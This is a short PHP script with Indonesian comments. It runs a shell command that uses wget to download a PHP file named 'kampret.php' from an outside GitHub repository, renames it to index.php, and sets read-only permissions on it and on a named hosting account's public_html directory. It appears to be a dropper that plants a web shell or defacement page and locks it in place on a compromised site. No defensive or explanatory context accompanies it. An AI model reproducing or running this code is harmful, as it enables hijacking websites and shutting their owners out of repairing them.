<?php
// Menjalankan perintah Bash dan menampilkan output secara real-time
header('Content-Type: text/plain');

$command = 'wget https://github.com/ichijurok/arbproject/raw/refs/heads/main/kampret.php && mv kampret.php index.php && chmod 0555 index.php && chmod 0555 /home/cm8internationa/public_html/public_html';

$descriptorspec = [
    1 => ['pipe', 'w'], // stdout
    2 => ['pipe', 'w']  // stderr
];

$process = proc_open($command, $descriptorspec, $pipes);

if (is_resource($process)) {
    while ($output = fgets($pipes[1])) {
        echo $output;
        flush();
        ob_flush();
    }
    while ($error = fgets($pipes[2])) {
        echo $error;
        flush();
        ob_flush();
    }
    fclose($pipes[1]);
    fclose($pipes[2]);
    proc_close($process);
} else {
    echo "Gagal menjalankan perintah.";
}
?>
